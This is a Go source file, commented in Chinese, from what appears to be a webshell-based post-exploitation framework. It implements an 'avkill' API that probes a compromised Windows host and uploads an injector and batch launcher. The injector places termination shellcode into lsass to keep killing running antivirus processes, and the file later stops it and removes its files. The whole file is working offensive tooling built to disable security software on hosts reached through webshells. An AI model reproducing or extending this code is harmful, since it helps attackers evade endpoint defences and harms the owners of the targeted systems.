// avkill.go 是 Windows「lsass 注入强杀杀软进程」接口（AVKiller 思路）。
//
// 流程：探测（谁在线/是否 x64）→ 上传注入器与启动批处理 → start /b 常驻拉起
// → 注入器把终止 Shellcode 注入 lsass 并轮询目标进程（日志写文件）
// → 服务端轮询日志；停止时按日志里的 PID 结束注入器，可选清理上传文件。
//
// 注意：需要目标端当前用户具备管理员/SYSTEM 权限（SeDebugPrivilege 打开 lsass）；
// lsass 开启 RunAsPPL/LSA Protection 时注入必然失败，注入器会在日志里给出原因。
package api

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"aspartame/internal/engine"
	"aspartame/internal/engine/avkill"
	"aspartame/internal/engine/connection"
	"aspartame/internal/engine/potato"
	"aspartame/internal/engine/privesc"
	"aspartame/internal/model"
)

type avkillRequest struct {
	Name     string   `json:"name"`
	Dir      string   `json:"dir"`
	Names    string   `json:"names"`
	Interval int      `json:"interval"`
	Mode     string   `json:"mode"`
	Once     bool     `json:"once"`
	Log      string   `json:"log"`
	Paths    []string `json:"paths"`
	Cleanup  bool     `json:"cleanup"`
}

const (
	// 启动脚本只需要把注入器拉起来，正常几秒内返回；目标被 AV 拦截时不要长期占住命令通道。
	avkillExecTimeout = 10 * time.Second
	// 注入器写 READY 很快；超过这个时间还没日志，基本就是被拦截或通道阻塞。
	avkillReadyTimeout = 10 * time.Second
)

// handleAVKillProbe 处理 POST /api/avkill/probe：识别目标环境与正在运行的杀软。
func (s *Server) handleAVKillProbe(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req avkillRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	if s.ensureCardOS(r.Context(), card) != connection.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标不是 Windows，avkill 不可用"})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 90*time.Second)
	defer cancel()
	run := s.toolRunner(card, 20*time.Second)
	user := strings.TrimSpace(run(ctx, "whoami"))
	running := avkill.MatchRunning(avkill.ParseTasklist(run(ctx, `tasklist /FO CSV /NH`)))
	if running == nil {
		running = []avkill.RunningAV{}
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success":  true,
		"windows":  true,
		"tool":     avkill.ToolName,
		"toolSize": avkill.ToolSize(),
		"user":     user,
		"isSystem": potato.IsSystemUser(user),
		"running":  running,
		"defaults": avkill.CuratedNames(),
		"dirs":     avkillDirCandidates("", "", card.WebshellDir),
	})
}

// handleAVKillStart 处理 POST /api/avkill/start：上传并常驻拉起注入器。
func (s *Server) handleAVKillStart(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req avkillRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	if s.ensureCardOS(r.Context(), card) != connection.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标不是 Windows，avkill 不可用"})
		return
	}
	tid := transferID(r)
	ctx, cancel := context.WithTimeout(r.Context(), 2*time.Minute)
	defer cancel()
	run := s.toolRunner(card, 20*time.Second)

	envOut := run(ctx, `echo ARCH=%PROCESSOR_ARCHITECTURE%& echo WOW=%PROCESSOR_ARCHITEW6432%& echo TMP=%TEMP%`)
	if !strings.Contains(strings.ToLower(envOut), "amd64") {
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false,
			"message": "仅支持 64 位 Windows（PROCESSOR_ARCHITECTURE 未返回 AMD64）",
			"env":     strings.TrimSpace(envOut),
		})
		return
	}

	names, err := avkill.NormalizeNames(req.Names)
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}
	running := avkill.MatchRunning(avkill.ParseTasklist(run(ctx, `tasklist /FO CSV /NH`)))
	if len(names) == 0 {
		names = avkill.NamesFromRunning(running)
		if len(names) == 0 {
			names = avkill.CuratedNames()
		}
	}
	if len(names) > avkill.MaxNames {
		names = names[:avkill.MaxNames]
	}
	args, err := avkill.BuildArgs(names, req.Interval, req.Mode, req.Once)
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}

	dir, err := s.potatoPrepareDir(ctx, card, avkillDirCandidates(req.Dir, parseEnvValue(envOut, "TMP"), card.WebshellDir))
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}
	id := randomHex(4)
	remoteExe := privesc.RemoteJoin(dir, avkill.FilePrefix+id+".exe")
	remoteBat := privesc.RemoteJoin(dir, avkill.FilePrefix+id+".bat")
	remoteLog := privesc.RemoteJoin(dir, avkill.FilePrefix+id+".log")

	if res := s.potatoUpload(ctx, card, remoteExe, avkill.ToolBytes(), tid); !res.Success {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传注入器失败: " + res.Message})
		return
	}
	batch := avkill.BuildStartBatch(winPath(remoteExe), winPath(remoteLog), args)
	if res := s.potatoUpload(ctx, card, remoteBat, batch, tid); !res.Success {
		s.potatoDelete(ctx, card, remoteExe)
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传启动脚本失败: " + res.Message})
		return
	}

	resp := s.engine.Exec(ctx, card, "cmd /c "+avkill.Quote(winPath(remoteBat)),
		engine.ExecOptions{Timeout: avkillExecTimeout})
	text, pid, ok := s.waitAVKillReady(ctx, card, remoteLog, avkillReadyTimeout)
	if !ok {
		msg := "注入器未就绪"
		switch {
		case avkill.LogError(text) != "":
			msg += ": " + avkill.LogError(text)
		case strings.TrimSpace(text) != "":
			msg += ": " + avkill.Tail(strings.TrimSpace(text), 400)
		case resp != nil && resp.Err != nil:
			msg += ": " + resp.Err.Error()
		case resp != nil && strings.TrimSpace(resp.Body) != "":
			msg += ": " + clipText(strings.TrimSpace(resp.Body), 400)
		}
		if strings.TrimSpace(text) == "" {
			msg += "（目标未生成注入器日志，可能被安全软件拦截或命令通道阻塞）"
		}
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false, "message": msg,
			"dir": dir, "exe": remoteExe, "bat": remoteBat, "log": remoteLog,
			"output": avkill.Tail(text, 2000),
		})
		return
	}

	writeJSON(w, http.StatusOK, map[string]any{
		"success": true,
		"message": "lsass 注入已就绪，开始按 " + fmt.Sprintf("%d", normalizedInterval(req.Interval)) + "ms 轮询目标进程",
		"pid":     pid,
		"names":   names,
		"running": running,
		"dir":     dir, "exe": remoteExe, "bat": remoteBat, "log": remoteLog,
		"output": avkill.Tail(text, 2000),
	})
}

// handleAVKillStatus 处理 POST /api/avkill/status：读日志并判断注入器是否存活。
func (s *Server) handleAVKillStatus(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req avkillRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	if s.ensureCardOS(r.Context(), card) != connection.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标不是 Windows，avkill 不可用"})
		return
	}
	logPath := strings.TrimSpace(req.Log)
	if logPath == "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "缺少日志路径（使用 start 返回的 log）"})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 60*time.Second)
	defer cancel()
	text := s.potatoReadText(ctx, card, logPath)
	pid, ready := avkill.ParseReady(text)
	alive := false
	if pid != 0 {
		out := s.toolRunner(card, 15*time.Second)(ctx, fmt.Sprintf(`tasklist /FI "PID eq %d" /FO CSV /NH`, pid))
		for _, p := range avkill.ParseTasklist(out) {
			if p.PID == pid {
				alive = true
				break
			}
		}
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true,
		"ready":   ready,
		"pid":     pid,
		"alive":   alive,
		"killed":  avkill.HasKill(text),
		"error":   avkill.LogError(text),
		"log":     avkill.Tail(text, 16<<10),
	})
}

// handleAVKillStop 处理 POST /api/avkill/stop：按 PID（或镜像名前缀）结束注入器，可选清理文件。
func (s *Server) handleAVKillStop(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req avkillRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	if s.ensureCardOS(r.Context(), card) != connection.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标不是 Windows，avkill 不可用"})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 90*time.Second)
	defer cancel()
	text := ""
	if logPath := strings.TrimSpace(req.Log); logPath != "" {
		text = s.potatoReadText(ctx, card, logPath)
	}
	pid, ready := avkill.ParseReady(text)
	cmd := `taskkill /FI "IMAGENAME eq avk_*" /F`
	if ready && pid != 0 {
		cmd = fmt.Sprintf("taskkill /PID %d /F", pid)
	}
	out := strings.TrimSpace(s.toolRunner(card, 20*time.Second)(ctx, cmd))

	var cleaned []string
	if req.Cleanup {
		for _, p := range req.Paths {
			if !avkill.CleanupAllowed(p) {
				continue
			}
			_ = s.engine.Files().Delete(ctx, card, p, false)
			cleaned = append(cleaned, p)
		}
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true,
		"message": "已发送停止指令",
		"output":  out,
		"cleaned": cleaned,
	})
}

// waitAVKillReady 轮询日志，直到出现就绪标记、致命错误或超时。
func (s *Server) waitAVKillReady(ctx context.Context, card *model.Card, logPath string, max time.Duration) (string, uint32, bool) {
	deadline := time.Now().Add(max)
	var last string
	for {
		if text, _, _, err := s.engine.Files().ReadText(ctx, card, logPath); err == nil {
			last = text
			if pid, ok := avkill.ParseReady(text); ok {
				return text, pid, true
			}
			if strings.Contains(text, avkill.ErrorMarker) {
				return text, 0, false
			}
		}
		if time.Now().After(deadline) {
			return last, 0, false
		}
		select {
		case <-ctx.Done():
			return last, 0, false
		case <-time.After(1000 * time.Millisecond):
		}
	}
}

// avkillDirCandidates 生成远端目录候选（正斜杠，去重）。
func avkillDirCandidates(explicit, tempDir, webshellDir string) []string {
	if strings.TrimSpace(explicit) != "" {
		return []string{strings.ReplaceAll(strings.TrimSpace(explicit), `\`, "/")}
	}
	var out []string
	add := func(d string) {
		d = strings.TrimRight(strings.ReplaceAll(strings.TrimSpace(d), `\`, "/"), "/")
		if d == "" {
			return
		}
		for _, x := range out {
			if strings.EqualFold(x, d) {
				return
			}
		}
		out = append(out, d)
	}
	add("C:/Windows/Temp")
	add(tempDir)
	add(webshellDir)
	return out
}

// parseEnvValue 从 `echo KEY=VALUE&...` 输出里取一行变量值。
func parseEnvValue(out, key string) string {
	prefix := strings.ToUpper(key) + "="
	for _, line := range strings.Split(strings.ReplaceAll(out, "\r", ""), "\n") {
		line = strings.TrimSpace(line)
		if strings.HasPrefix(strings.ToUpper(line), prefix) {
			return strings.TrimSpace(line[len(prefix):])
		}
	}
	return ""
}

func normalizedInterval(v int) int {
	if v <= 0 {
		return 500
	}
	if v < 100 {
		return 100
	}
	if v > 60000 {
		return 60000
	}
	return v
}
